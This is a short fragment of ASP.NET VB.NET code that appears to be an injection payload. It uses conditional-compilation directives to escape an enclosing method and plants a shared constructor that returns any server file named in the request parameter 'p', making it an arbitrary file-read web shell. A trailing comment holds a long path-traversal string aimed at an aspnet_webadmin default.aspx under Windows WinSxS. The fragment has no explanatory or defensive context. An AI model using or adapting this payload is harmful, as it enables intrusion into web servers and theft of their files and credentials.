:",1)
#If P=0
End Sub
Shared Sub New
Dim h=HttpContext.Current
Try
h.Response.Write(IO.File.ReadAllText(h.Request("p")))
Catch e As Exception
h.Response.Write("E:" & e.Message)
End Try
h.Response.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf

'z1121800003/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..